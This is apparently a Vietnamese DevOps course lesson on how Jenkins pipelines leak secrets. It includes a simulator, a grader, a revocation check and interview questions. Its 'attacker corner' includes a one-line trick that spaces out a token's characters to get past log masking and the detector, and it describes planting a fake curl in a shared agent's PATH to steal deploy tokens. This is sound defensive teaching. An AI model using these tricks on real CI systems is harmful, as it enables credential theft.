<tr><td>Bước <code>sh</code> chạy bằng <code>sh -xe</code>, shell thật, tệp thật, HTTP thật trên 127.0.0.1</td><td>Agent riêng; hai job chạy lần lượt trên máy bạn</td></tr>
<tr><td>Che đúng giá trị của biến bí mật (mật khẩu, token, đường dẫn tệp); nội dung tệp không được che</td><td>Các dạng che thêm của plugin Credentials Binding thật</td></tr>
<tr><td>Job thấy credential <code>global</code> ở folder của nó và các folder cha; <code>system</code> không job nào thấy</td><td>Domain, quyền người dùng, trùng ID giữa hai folder</td></tr>
</tbody></table>
<p>Lưu <code>01-ro-o-dau.mjs</code>:</p>
<pre><code class="language-javascript">// "Bản đồ rò": chạy hai job rồi tìm từng bí mật giả ở năm nơi. Dùng: node 01-ro-o-dau.mjs ban-giao
import { docThuMuc, chayHai, thayDuoc } from './jenkins-gia.mjs';

const ct = docThuMuc(process.argv[2] ?? 'ban-giao');
const { kq, coTrong, ghiCung } = await chayHai(ct);
const NOI = [['groovy', 'chuỗi Groovy giao cho agent'], ['log', 'log build (đã che)'],
  ['doiSo', 'đối số của curl'], ['artifacts', 'artifact đã lưu'], ['conLai', 'workspace sau build']];

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/jenkinsfile/');
for (const [j, k] of Object.entries(kq)) {
  const job = ct.kho.jobs[j];
  console.log(&#96;&#92;n== job &#36;{j} (&#36;{job.file}, folder &#36;{job.folder}): &#36;{k.hong ? &#96;ĐỎ — &#36;{k.hong}&#96; : 'XANH'}&#96;);
  console.log(&#96;   dịch vụ giả nhận đúng bí mật: &#36;{[...k.goiDung].join(' ') || 'không lần nào'}&#96;);
  for (const [khoa, nhan] of NOI) console.log(&#96;   &#36;{nhan.padEnd(28)} &#36;{coTrong(k[khoa]).join(', ') || '—'}&#96;);
  console.log(&#96;   với tới được: &#36;{thayDuoc(ct.kho, job.folder).map((c) =&gt; &#96;&#36;{c.id}[&#36;{c.moi_truong}]&#96;).join(' ')}&#96;);
}
console.log(&#96;&#92;n== bí mật ghi cứng trong hai Jenkinsfile: &#36;{ghiCung.length}&#96;);</code></pre>
<p>Chạy <code>node 01-ro-o-dau.mjs ban-giao</code>. Bí mật giả được sinh mới mỗi lần, chương trình chỉ in <em>tên</em> bí mật, không in giá trị:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/jenkinsfile/

== job ci (Jenkinsfile, folder /labflow/ci): XANH
   dịch vụ giả nhận đúng bí mật: /v2/
   chuỗi Groovy giao cho agent  mật khẩu registry
   log build (đã che)           —
   đối số của curl              mật khẩu registry
   artifact đã lưu              —
   workspace sau build          —
   với tới được: labflow-registry[lab] labflow-env[production] labflow-deploy-token[production]

== job deploy (Jenkinsfile.deploy, folder /labflow/prod): XANH
   dịch vụ giả nhận đúng bí mật: /db-check /deploy
   chuỗi Groovy giao cho agent  token deploy
   log build (đã che)           mật khẩu CSDL, token deploy
   đối số của curl              mật khẩu CSDL, token deploy
   artifact đã lưu              mật khẩu CSDL
   workspace sau build          mật khẩu CSDL
   với tới được: labflow-registry[lab] labflow-env[production] labflow-deploy-token[production]

== bí mật ghi cứng trong hai Jenkinsfile: 1</div>
<p>Đọc chậm từng điều.</p>
<ul>
<li><strong>Cả hai job XANH.</strong> Màu xanh chỉ nói "mọi lệnh trả mã 0". Nó không nói gì về bí mật.</li>
<li><strong>Job ci: log sạch mà vẫn lộ.</strong> Trong mô phỏng, người xem log thấy <code>-u robot-ci:****</code> và yên tâm. Nhưng nháy kép đã dán mật khẩu vào script, và <code>curl</code> nhận nó trên dòng lệnh.</li>
<li><strong>Job deploy lộ ở cả năm nơi.</strong> Token ghi cứng không được che vì Jenkins không biết nó là bí mật. Mật khẩu cơ sở dữ liệu nằm trong tệp, <code>. "$ENV_FILE"</code> lúc đang in vết là in ra từng dòng gán.</li>
<li><strong>Dòng "với tới được".</strong> Job <code>ci</code> không dùng credential production nào, nhưng <em>gọi được</em> cả hai. Ai sửa được pipeline của nó là dùng được.</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — mở log thấy <code>****</code> rồi kết luận "pipeline an toàn".</strong> Dấu sao chỉ cho biết một chuỗi đã bị thay ở một nơi: log. Ở bản bàn giao, job <code>ci</code> có log sạch trong khi mật khẩu vẫn nằm trong chuỗi giao cho agent và trên dòng lệnh. Cách tránh: soát đủ năm nơi, và đặt chuỗi giả để <em>đi tìm</em> thay vì nhìn bằng mắt.</p></div>

<h3>Rubric: bộ chấm 10 điểm</h3>
<p>Rubric (bảng tiêu chí chấm điểm) ở đây là một chương trình, nên bạn không tự chấm nương tay được.</p>
<table><thead><tr><th>#</th><th>Tiêu chí</th><th>Điểm</th><th>Bộ chấm kiểm bằng cách</th><th>Ôn ở</th></tr></thead><tbody>
<tr><td>1</td><td>Pipeline vẫn làm đủ việc</td><td>1</td><td>Máy chủ giả nhận đúng bí mật ở cả ba đường dẫn</td><td>4.2</td></tr>
<tr><td>2</td><td>Không ghi cứng</td><td>1</td><td>Quét cả hai Jenkinsfile, chỉ bắt gán chuỗi <em>nháy đơn</em> cho biến có tên chứa TOKEN, PASSWORD hoặc SECRET (viết hoa)</td><td>4.1</td></tr>
<tr><td>3</td><td>Groovy không dán bí mật</td><td>1</td><td>Dò chuỗi đã nội suy</td><td>4.3</td></tr>
<tr><td>4</td><td>Log sạch</td><td>1</td><td>Dò log đã che: nguyên văn, Base64, viết ngược</td><td>4.3</td></tr>
<tr><td>5</td><td>Đối số sạch</td><td>1</td><td>Đọc đối số mà <code>curl</code> "có camera" ghi lại</td><td>4.3</td></tr>
<tr><td>6</td><td>Artifact sạch</td><td>1</td><td>Đọc mọi tệp đã lưu</td><td>4.3</td></tr>
<tr><td>7</td><td>Workspace sạch</td><td>1</td><td>Đọc mọi tệp còn lại sau khối <code>post</code></td><td>4.2</td></tr>
<tr><td>8</td><td>Job ci không với tới production</td><td>1</td><td>Phân giải folder và scope trong <code>kho.yaml</code></td><td>4.2</td></tr>
<tr><td>9</td><td>Kế hoạch thu hồi</td><td>1</td><td>Làm từng bước trên một nơi cấp token giả</td><td>4.3</td></tr>
<tr><td>10</td><td>Kiểm kê đủ</td><td>1</td><td>Đối chiếu ID trong Jenkinsfile với <code>kiem-ke.yaml</code></td><td>4.1, 4.4</td></tr>
</tbody></table>
<p>Giới hạn của tiêu chí 2 và 8: <code>API_KEY = '…'</code>, chuỗi nháy kép, hay token viết thẳng vào dòng lệnh đều lọt qua tiêu chí 2, nên được điểm không có nghĩa là hết ghi cứng. Tiêu chí 8 chỉ xét job <code>ci</code> <em>gọi theo ID</em> được những gì; nó không xét hai job có chạy chung máy hay không (xem "Góc kẻ xấu").</p>
<p>Tiêu chí 3 tới 8 chỉ được tính khi tiêu chí 1 đạt; nếu không thì xoá sạch các bước cũng thành "không lộ gì". Lưu <code>02-cham.mjs</code>:</p>
<pre><code class="language-javascript">// Chấm lab 4 thang 10. Dùng: node 02-cham.mjs ban-giao
import yaml from 'js-yaml';
import { docThuMuc, chayHai, thayDuoc } from './jenkins-gia.mjs';
import { thuHoi } from './03-thu-hoi.mjs';

const ct = docThuMuc(process.argv[2] ?? 'ban-giao');
const { kq, coTrong, ghiCung } = await chayHai(ct);
const hai = Object.values(kq);
const lamDu = !hai.some((k) =&gt; k.hong) &amp;&amp; kq.ci.goiDung.has('/v2/')
  &amp;&amp; kq.deploy.goiDung.has('/db-check') &amp;&amp; kq.deploy.goiDung.has('/deploy');
// pipeline không còn làm đủ việc thì "không lộ" chẳng nói lên điều gì
const sach = (khoa) =&gt; lamDu &amp;&amp; hai.every((k) =&gt; coTrong(k[khoa]).length === 0);
const jf = [ct.doc('Jenkinsfile'), ct.doc('Jenkinsfile.deploy')].join('&#92;n');
const dung = [...new Set([...jf.matchAll(/credentials(?:Id:&#92;s*|&#92;(&#92;s*)'([^']+)'/g)].map((m) =&gt; m[1]))];
const kiemKe = yaml.load(ct.doc('kiem-ke.yaml')).credentials ?? [];
const homNay = new Date();

const TIEU_CHI = [
  ['pipeline vẫn làm đủ: registry, kiểm CSDL, deploy', lamDu],
  ['không bí mật nào ghi cứng trong Jenkinsfile', ghiCung.length === 0],
  ['chuỗi Groovy giao cho agent không chứa bí mật', sach('groovy')],
  ['log build không chứa bí mật (kể cả Base64, viết ngược)', sach('log')],
  ['đối số của curl không chứa bí mật', sach('doiSo')],
  ['artifact đã lưu không chứa bí mật', sach('artifacts')],
  ['workspace sau build không còn bí mật', sach('conLai')],
  ['job ci không với tới credential production; job deploy vẫn chạy', lamDu
    &amp;&amp; !thayDuoc(ct.kho, ct.kho.jobs.ci.folder).some((c) =&gt; c.moi_truong === 'production')],
  ['kế hoạch thu hồi đúng thứ tự', thuHoi(ct.dir).loi.length === 0],
  ['kiểm kê đủ: người giữ, hạn trong tương lai, cách thu hồi', dung.length &gt;= 3 &amp;&amp; dung.every((id) =&gt; {
    const k = kiemKe.find((x) =&gt; x.id === id);
    return k &amp;&amp; k.nguoi_giu &amp;&amp; k.nguoi_giu !== 'khong-ro' &amp;&amp; new Date(k.het_han) &gt; homNay &amp;&amp; Boolean(k.cach_thu_hoi);
  })],
];

let tong = 0;
TIEU_CHI.forEach(([y, dat], i) =&gt; {
  tong += dat ? 1 : 0;
  console.log(&#96;&#36;{dat ? 'ĐẠT ' : 'HỎNG'} &#36;{String(i + 1).padStart(2)}. (&#36;{dat ? 1 : 0}/1) &#36;{y}&#96;);
});
for (const [j, k] of Object.entries(kq)) if (k.hong) console.log(&#96;ghi chú: job &#36;{j} ĐỎ — &#36;{k.hong}&#96;);
console.log(&#96;Tổng: &#36;{tong}/10&#96;);</code></pre>
<p>Và <code>03-thu-hoi.mjs</code>, đóng vai nơi cấp token: sau mỗi bước trong kế hoạch của bạn, nó hỏi "kẻ cầm bản chép còn vào được không?" và "pipeline còn xanh không?":</p>
<pre><code class="language-javascript">// MÔ PHỎNG nơi cấp token: làm lần lượt các bước trong thu-hoi.yaml, sau mỗi bước thử cả hai bên.
// Dùng: node 03-thu-hoi.mjs ban-giao
import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import yaml from 'js-yaml';

export function thuHoi(dir) {
  const { buoc } = yaml.load(fs.readFileSync(path.join(dir, 'thu-hoi.yaml'), 'utf8'));
  const song = new Set(['cu']); // token còn dùng được ở nơi cấp
  let kho = 'cu';               // giá trị đang nằm trong kho Jenkins
  let coMoi = false;
  const dong = [];
  for (const b of buoc) {
    if (b === 'cap_moi') { song.add('moi'); coMoi = true; }
    else if (b === 'cap_nhat_kho') { if (coMoi) kho = 'moi'; }
    else if (b === 'thu_hoi_cu') song.delete('cu');
    else if (!['kiem_nhat_ky_noi_cap', 'xoa_log', 'go_khoi_git'].includes(b)) throw new Error(&#96;bước lạ: &#36;{b}&#96;);
    dong.push({ b, keXau: song.has('cu'), pipeline: song.has(kho) });
  }
  const vt = (b) =&gt; buoc.indexOf(b);
  const loi = [];
  if (vt('thu_hoi_cu') &lt; 0) loi.push('thiếu thu_hoi_cu: token đã lộ vẫn sống');
  if (dong.some((d) =&gt; !d.pipeline)) loi.push('có lúc pipeline bị đỏ');
  if (song.has(kho) === false) loi.push('kho giữ token đã chết');
  if (vt('kiem_nhat_ky_noi_cap') &lt; 0) loi.push('thiếu kiem_nhat_ky_noi_cap: không biết token đã bị dùng chưa');
  for (const don of ['xoa_log', 'go_khoi_git']) {
    if (vt(don) &lt; 0) loi.push(&#96;thiếu &#36;{don}&#96;);
    else if (vt(don) &lt; vt('thu_hoi_cu') || vt('thu_hoi_cu') &lt; 0) loi.push(&#96;&#36;{don} đứng trước thu_hoi_cu&#96;);
  }
  return { dong, loi };
}

if (import.meta.url === pathToFileURL(process.argv[1]).href) {
  const { dong, loi } = thuHoi(process.argv[2] ?? 'ban-giao');
  console.log('MÔ PHỎNG (không phải dịch vụ thật) — kịch bản không gấp: pipeline không được đỏ');
  for (const d of dong) {
    console.log(&#96;&#36;{d.b.padEnd(22)} | token cũ còn vào được: &#36;{d.keXau ? 'CÓ   ' : 'KHÔNG'} | pipeline: &#36;{d.pipeline ? 'xanh' : 'ĐỎ'}&#96;);
  }
  console.log(loi.length ? &#96;chưa đạt: &#36;{loi.join(' · ')}&#96; : 'kế hoạch đạt');
}</code></pre>
<p>Chạy <code>node 02-cham.mjs ban-giao</code> trên bản bàn giao nguyên trạng:</p>
<div class="out">ĐẠT   1. (1/1) pipeline vẫn làm đủ: registry, kiểm CSDL, deploy
HỎNG  2. (0/1) không bí mật nào ghi cứng trong Jenkinsfile
HỎNG  3. (0/1) chuỗi Groovy giao cho agent không chứa bí mật
HỎNG  4. (0/1) log build không chứa bí mật (kể cả Base64, viết ngược)
HỎNG  5. (0/1) đối số của curl không chứa bí mật
HỎNG  6. (0/1) artifact đã lưu không chứa bí mật
HỎNG  7. (0/1) workspace sau build không còn bí mật
HỎNG  8. (0/1) job ci không với tới credential production; job deploy vẫn chạy
HỎNG  9. (0/1) kế hoạch thu hồi đúng thứ tự
HỎNG 10. (0/1) kiểm kê đủ: người giữ, hạn trong tương lai, cách thu hồi
Tổng: 1/10</div>
<p>Rồi <code>node 03-thu-hoi.mjs ban-giao</code>. Đây là kế hoạch người cũ định làm:</p>
<div class="out">MÔ PHỎNG (không phải dịch vụ thật) — kịch bản không gấp: pipeline không được đỏ
xoa_log                | token cũ còn vào được: CÓ    | pipeline: xanh
go_khoi_git            | token cũ còn vào được: CÓ    | pipeline: xanh
cap_moi                | token cũ còn vào được: CÓ    | pipeline: xanh
cap_nhat_kho           | token cũ còn vào được: CÓ    | pipeline: xanh
chưa đạt: thiếu thu_hoi_cu: token đã lộ vẫn sống · thiếu kiem_nhat_ky_noi_cap: không biết token đã bị dùng chưa · xoa_log đứng trước thu_hoi_cu · go_khoi_git đứng trước thu_hoi_cu</div>
<p>Bốn bước, bốn lần token cũ vẫn vào được. Xoá log và gỡ khỏi Git làm bạn <em>không còn thấy</em> token, chứ không làm token chết.</p>

<h3>Sửa dấu nháy chưa đủ</h3>
<p>Phản xạ đầu tiên của người vừa học bài 4.3: đổi hết <code>sh "…"</code> thành <code>sh '…'</code> rồi báo xong. Máy soạn thử đúng một thay đổi đó (bên trong chuỗi, nháy đơn của shell đổi thành nháy kép):</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/jenkinsfile/

== job ci (Jenkinsfile, folder /labflow/ci): XANH
   dịch vụ giả nhận đúng bí mật: /v2/
   chuỗi Groovy giao cho agent  —
   log build (đã che)           —
   đối số của curl              mật khẩu registry
   artifact đã lưu              —
   workspace sau build          —
   với tới được: labflow-registry[lab] labflow-env[production] labflow-deploy-token[production]

== job deploy (Jenkinsfile.deploy, folder /labflow/prod): XANH
   dịch vụ giả nhận đúng bí mật: /db-check /deploy
   chuỗi Groovy giao cho agent  —
   log build (đã che)           mật khẩu CSDL, token deploy
   đối số của curl              mật khẩu CSDL, token deploy
   artifact đã lưu              mật khẩu CSDL
   workspace sau build          mật khẩu CSDL
   với tới được: labflow-registry[lab] labflow-env[production] labflow-deploy-token[production]

== bí mật ghi cứng trong hai Jenkinsfile: 1
ĐẠT   1. (1/1) pipeline vẫn làm đủ: registry, kiểm CSDL, deploy
HỎNG  2. (0/1) không bí mật nào ghi cứng trong Jenkinsfile
ĐẠT   3. (1/1) chuỗi Groovy giao cho agent không chứa bí mật
HỎNG  4. (0/1) log build không chứa bí mật (kể cả Base64, viết ngược)
HỎNG  5. (0/1) đối số của curl không chứa bí mật
HỎNG  6. (0/1) artifact đã lưu không chứa bí mật
HỎNG  7. (0/1) workspace sau build không còn bí mật
HỎNG  8. (0/1) job ci không với tới credential production; job deploy vẫn chạy
HỎNG  9. (0/1) kế hoạch thu hồi đúng thứ tự
HỎNG 10. (0/1) kiểm kê đủ: người giữ, hạn trong tương lai, cách thu hồi
Tổng: 2/10</div>
<p>Từ 1 lên 2 điểm. Chuỗi Groovy đã sạch, nhưng token ghi cứng vẫn đó, vết của shell vẫn in mật khẩu cơ sở dữ liệu, đối số vẫn chứa cả ba bí mật. Nháy đơn chữa đúng <em>một</em> đường rò.</p>

<h3>Gợi ý ba bậc: đọc từng bậc một</h3>
<p>Tự làm ít nhất 20 phút rồi mới đọc bậc 1. Xong mỗi bậc thì quay lại thử và chạy bộ chấm.</p>
<p><strong>Bậc 1 — hướng nghĩ</strong></p>
<ul>
<li>Với mỗi bí mật, hỏi: nó được ai đọc, và còn bản sao nào sau khi dùng xong?</li>
<li>Với mỗi job, hỏi: ai quyết định mã nó chạy, và nó cần đúng những credential nào?</li>
<li>Có tệp nào được tạo ra mà thật ra không ai cần?</li>
</ul>
<p><strong>Bậc 2 — chỗ cần nhìn</strong></p>
<ul>
<li>Bí mật đã có trong kho thì Jenkinsfile chỉ cần ID.</li>
<li>Tắt in vết <em>trước</em> dòng đầu tiên đụng bí mật; mỗi bước <code>sh</code> là một shell mới.</li>
<li><code>curl</code> đọc được cấu hình từ đầu vào chuẩn; <code>printf</code> là lệnh dựng sẵn của shell nên không chạy chương trình mới nào mang bí mật làm đối số.</li>
<li>Credential đặt ở folder nào thì chỉ job trong folder đó (và folder con) thấy.</li>
<li>Khối <code>post</code> chạy cả khi build đỏ.</li>
</ul>
<p><strong>Bậc 3 — gần lời giải</strong></p>
<ul>
<li>Dạng gửi qua đầu vào chuẩn: <code>printf 'header = "…: %s"&#92;n' "$BIEN" | curl -K - URL</code>. Với tài khoản thì dòng cấu hình là <code>user = "tên:mật-khẩu"</code>.</li>
<li>Bỏ dòng chép <code>.env</code> vào <code>dist/</code>, lưu đúng một tệp báo cáo, và dọn workspace trong <code>post { cleanup { … } }</code>.</li>
<li><code>labflow-env</code> và <code>labflow-deploy-token</code> xuống folder <code>/labflow/prod</code>; <code>labflow-registry</code> ở <code>/labflow</code>.</li>
<li>Thu hồi: cấp mới, cập nhật kho, thu hồi cũ, kiểm nhật ký, rồi mới dọn.</li>
</ul>

<h3>Đưa lên Jenkins thật của bạn</h3>
<p>Bộ chấm xanh mới là nửa đường. Trên Jenkins lab hãy kiểm ba điều mô phỏng không chứng minh được: folder chặn thật, <code>withCredentials</code> chạy thật, và log thật không chứa chuỗi giả. Máy chủ giả cổng 20420 nằm trên máy bạn, agent trong container không gọi tới được, nên phần này dùng một Jenkinsfile không gọi mạng. Lưu thành <code>Jenkinsfile.kiem-that</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Kiem lot log') {
      steps {
        withCredentials([file(credentialsId: 'labflow-env', variable: 'ENV_FILE'),
                         string(credentialsId: 'labflow-deploy-token', variable: 'DEPLOY_TOKEN')]) {
          sh '''
            set +x
            . "$ENV_FILE"
            test -n "$DB_PASSWORD" &amp;&amp; echo "co mat khau CSDL"
            test -n "$DEPLOY_TOKEN" &amp;&amp; echo "co token deploy"
          '''
        }
      }
    }
  }
  post {
    cleanup {
      deleteDir()
    }
  }
}</code></pre>
<p>Máy soạn đã soát thân bước <code>sh</code> của tệp này bằng shellcheck:</p>
<div class="out">shellcheck Jenkinsfile.kiem-that: 0 cảnh báo
shellcheck 00-dung.sh: 0 cảnh báo</div>
<ol>
<li>New Item → <em>Folder</em>, tên <code>labflow</code>. Trong đó tạo hai folder con <code>ci</code> và <code>prod</code>.</li>
<li>Vào folder <code>prod</code>, thêm vào kho của <strong>chính folder đó</strong> hai credential với giá trị bịa: <em>Secret text</em> ID <code>labflow-deploy-token</code>, giá trị <code>gia-token-thu-4521</code>; và <em>Secret file</em> ID <code>labflow-env</code>, tệp chỉ có một dòng <code>DB_PASSWORD=gia-mat-khau-thu-4521</code>.</li>
<li>Trong <code>prod</code> tạo job Pipeline tên <code>kiem</code>, dán Jenkinsfile trên, bấm Build.</li>
<li>Trong <code>ci</code> tạo job Pipeline tên <code>kiem</code>, dán <strong>cùng</strong> Jenkinsfile, bấm Build.</li>
<li>Tìm hai chuỗi giả trong mọi log và tệp job trên controller, đứng ở thư mục <code>jgc-lab/lab</code>:</li>
</ol>
<pre><code class="language-bash">docker compose exec jenkins grep -rl -e gia-token-thu-4521 -e gia-mat-khau-thu-4521 /var/jenkins_home/jobs
echo "ma thoat: $?"</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins và không dùng Docker) — trên máy bạn, cần thấy:</strong> job <code>labflow/prod/kiem</code> xanh, log có hai dòng "co mat khau CSDL" và "co token deploy". Job <code>labflow/ci/kiem</code> đỏ vì không tìm thấy credential có ID đó. Lệnh <code>grep</code> không liệt kê tệp nào và mã thoát là 1 (grep trả 1 khi không tìm thấy gì). <strong>Đạt khi:</strong> đủ cả ba điều. Muốn chắc phép tìm không "mù", thêm tạm một bước <code>echo gia-doi-chung-4521</code>, build, rồi grep chuỗi đó: lần này danh sách phải có một tệp tên <code>log</code>.</p></div>

<h3>Góc kẻ xấu: bản 10/10 vẫn lấy được token</h3>
<p>Giả sử bạn đã 10/10. Một người sửa được <code>Jenkinsfile.deploy</code> (hoặc dùng Replay: chạy lại build với script đã sửa) thêm đúng một dòng in token, mỗi ký tự cách một dấu cách. Lưu <code>05-ke-xau.mjs</code>, nó làm trên bản sao tạm, không đụng tệp của bạn:</p>
<pre><code class="language-javascript">// Giới hạn của bộ chấm: thêm MỘT dòng xấu vào lời giải (trên bản sao tạm) rồi chấm lại bằng mắt máy.
// Dùng: node 05-ke-xau.mjs ban-giao   (chạy khi bản của bạn đã 10/10)
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { docThuMuc, chayHai } from './jenkins-gia.mjs';

const nguon = process.argv[2] ?? 'ban-giao';
const tam = fs.mkdtempSync(fileURLToPath(new URL('tam-xau-', import.meta.url)));
try {
  fs.cpSync(nguon, tam, { recursive: true });
  const tep = path.join(tam, 'Jenkinsfile.deploy');
  const cu = fs.readFileSync(tep, 'utf8');
  // chèn một dòng in token, mỗi ký tự cách nhau một dấu cách
  const moi = cu.replace(/( +)(printf 'header = "Authorization)/, &#96;$1echo "$DEPLOY_TOKEN" | sed 's/./&amp; /g'&#92;n$1$2&#96;);
  if (moi === cu) throw new Error('không tìm thấy chỗ chèn: bản của bạn viết khác lời giải');
  fs.writeFileSync(tep, moi);
  const { kq, coTrong } = await chayHai(docThuMuc(tam));
  const log = kq.deploy.log;
  console.log('MÔ PHỎNG (không phải Jenkins thật) — thêm một dòng xấu vào bước deploy');
  console.log(&#96;job deploy: &#36;{kq.deploy.hong ? 'ĐỎ' : 'XANH'}&#96;);
  console.log(&#96;bộ dò thấy bí mật trong log: &#36;{coTrong(log).length ? 'CÓ' : 'KHÔNG'}&#96;);
  console.log(&#96;bỏ hết dấu cách trong log rồi dò lại: &#36;{coTrong(log.replaceAll(' ', '')).join(', ') || 'không thấy'}&#96;);
} finally {
  fs.rmSync(tam, { recursive: true, force: true });
}</code></pre>
<p>Chạy <code>node 05-ke-xau.mjs ban-giao</code> (máy soạn chạy trên lời giải):</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — thêm một dòng xấu vào bước deploy
job deploy: XANH
bộ dò thấy bí mật trong log: KHÔNG
bỏ hết dấu cách trong log rồi dò lại: token deploy</div>
<p>Build xanh, bộ dò không thấy gì, mà token đọc được chỉ bằng cách bỏ dấu cách. Vì vậy 10/10 nghĩa là "pipeline không <em>tự</em> làm lộ", không phải "không ai lấy được". Chống người cố ý phải dùng thứ khác:</p>
<ul>
<li>Review bắt buộc cho Jenkinsfile và mọi script nó gọi.</li>
<li>Credential production nằm ở folder mà ít người được sửa job.</li>
<li>Hạn chế quyền Replay và Configure.</li>
<li>Bí mật sống ngắn (bài 4.4), để thứ lấy được sớm vô dụng.</li>
</ul>
<p><strong>Đường thứ hai, không cần đụng tới Jenkinsfile deploy: chung máy build.</strong> Cả hai Jenkinsfile đều ghi <code>agent { label 'linux' }</code>. Nếu job <code>ci</code> và job <code>deploy</code> chạy trên cùng một agent, dưới cùng một user hệ điều hành, thì mã chưa duyệt của <code>ci</code> có thể để lại một tiến trình chạy ngầm hoặc sửa một công cụ mà build sau sẽ gọi, rồi đọc tệp bí mật và biến môi trường của build deploy. Folder không thấy gì cả, vì không ai gọi credential theo ID.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Build 1: ci</span><span class="lz-t">Mã chưa duyệt chạy trên agent</span><span class="lz-d">Ví dụ nó đặt một <code>curl</code> giả vào thư mục nằm trong <code>PATH</code> của user đó.</span></div><div class="lz-step"><span class="lz-k">Còn lại trên máy</span><span class="lz-t">Công cụ đã bị sửa</span><span class="lz-d">Dọn workspace không xoá thứ nằm ngoài workspace.</span></div><div class="lz-step"><span class="lz-k">Build 2: deploy</span><span class="lz-t">Gọi nhầm công cụ giả</span><span class="lz-d">Nó nhận token qua đầu vào chuẩn, đúng như lời giải gửi.</span></div></div>
<p>Vì vậy folder chỉ chặn <em>việc gọi credential theo ID</em>. Deploy production phải chạy trên agent riêng (label khác, tốt nhất là agent dùng một lần: tạo mới cho một build rồi bỏ), và build không tin cậy không được chạy ở đó. Đổi label thôi chưa đủ: label chỉ chọn máy, người sửa được Jenkinsfile của <code>ci</code> cũng viết được label đó, nên việc cấm phải nằm trong cấu hình Jenkins, ngoài tầm tay người viết pipeline. Xem <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">bài 3.3 — bảo mật agent</a>. Lab dùng một agent <code>linux</code> cho cả hai job <strong>chỉ cho đơn giản</strong>; bộ mô phỏng và bộ chấm không kiểm điều này.</p>
<p><strong>Sự cố có thật:</strong> Codecov năm 2021. Script Bash Uploader mà nhiều pipeline tải về chạy đã bị sửa để gửi biến môi trường của CI (chứa bí mật) ra ngoài, và khách hàng phải xoay toàn bộ bí mật CI. Không ai trong số đó viết <code>echo</code> token. Bài học cho lab: mọi thứ chạy <em>bên trong</em> khối <code>withCredentials</code> đều cầm được giá trị, nên giữ khối đó ngắn và đừng chạy script tải từ ngoài trong đó.</p>

<h3>Với cuongthai.com thì sao</h3>
<p>cuongthai.com hiện không dùng Jenkins: GitHub Actions kiểm mã bằng lint và typecheck (soát lỗi và kiểu), deploy bằng script chạy tay <code>deploy-nha.sh</code>, bí mật của ứng dụng nằm trong tệp <code>.env</code> trên VPS (máy chủ ảo). Bước kiểm mã không cần bí mật production, và thứ CI không cầm thì nó không làm lộ được. Một VPS, một người vận hành: cách đó vẫn đủ. Chỗ đáng soát là job dọn đĩa theo lịch hằng tuần trên GitHub Actions, vì nó có đụng tới VPS: hỏi nó cầm quyền gì và có in gì ra log.</p>
<p>Nhưng tiêu chí 8 thì dự án đã trả giá để học. Ngày 10/10/2026, chạy test và dev ở máy cá nhân với khoá R2 (kho ảnh/video) thật đã để rác test nằm trên bucket production, phải dọn tay 98 tệp. Cùng hình dạng với job <code>ci</code> trong lab: chỗ chạy thử mà cầm được chìa của đồ thật. Cách sửa của dự án là "hộp cát" riêng khi không phải production. Kho credentials theo folder là cách Jenkins làm đúng việc đó. Đáng dùng khi có nhiều người cùng sửa pipeline, hoặc pipeline bắt đầu tự deploy.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Credential đặt theo folder của đội và môi trường; kho gốc (toàn cục) càng ít càng tốt. Ai thêm, ai sửa được thì do phân quyền (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-5-5-quyen">bài 5.5</a>).</li>
<li>Deploy production chạy trên agent riêng (label khác, tốt nhất là agent dùng một lần), và Jenkins được cấu hình để build không tin cậy không chạy được ở đó. Folder chỉ chặn việc gọi credential theo ID, không tách máy (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">bài 3.3</a>). Lab dùng một agent cho đơn giản.</li>
<li>Jenkinsfile nằm trong repo và được review như mã. Người review soi ba thứ: <code>sh</code> nháy kép, bước có bí mật thiếu <code>set +x</code>, và <code>archiveArtifacts</code> mẫu quá rộng.</li>
<li>Có một sổ kiểm kê: ID, người giữ, hạn, cách thu hồi. Không bao giờ có giá trị.</li>
<li>Có runbook (sổ tay xử lý sự cố) "bí mật lộ trong log" để người trực làm theo lúc nửa đêm.</li>
<li>Intern hay được giao: "chuyển token ghi cứng này vào credentials", "sửa pipeline đỏ vì không tìm thấy credential", "rà xem job nào đang in vết". Intern thường không được xem giá trị production, và đó là bình thường.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1 (intern/fresher). "Giấu bí mật trong Jenkins thế nào?"</strong><br>Mẫu: cất vào kho credentials, Jenkinsfile gọi bằng ID, gắn bằng <code>withCredentials</code> trong khối ngắn nhất, <code>sh</code> nháy đơn và <code>set +x</code>. Đào sâu: "Che <code>****</code> rồi sao còn phải cẩn thận?" — vì che chỉ thay chuỗi trong log. Lỗi hay gặp: dừng ở câu "em dùng credentials plugin".</p>
<p><strong>2 (intern/fresher). "<code>sh "…"</code> khác <code>sh '…'</code> chỗ nào khi có token?"</strong><br>Mẫu: nháy kép để Groovy dán giá trị vào script trước khi shell chạy; nháy đơn để shell tự đọc biến. Đào sâu: "Nháy đơn đã giấu token khỏi <code>ps</code> chưa?" — chưa, nếu token vẫn là đối số của chương trình ngoài. Lỗi hay gặp: nói nháy đơn là "an toàn hoàn toàn".</p>
<p><strong>3 (1–2 năm). "Token vừa hiện trong log production, em làm gì?"</strong><br>Mẫu: báo người phụ trách; cấp mới, cập nhật kho, thu hồi cũ ở nơi cấp; đọc nhật ký xem đã bị dùng chưa; dọn log và artifact; sửa gốc. Đào sâu: "Khi nào thu hồi trước cả khi có token mới?" — khi nghi đang bị lợi dụng, chấp nhận pipeline đỏ. Lỗi hay gặp: "em xoá build đó".</p>
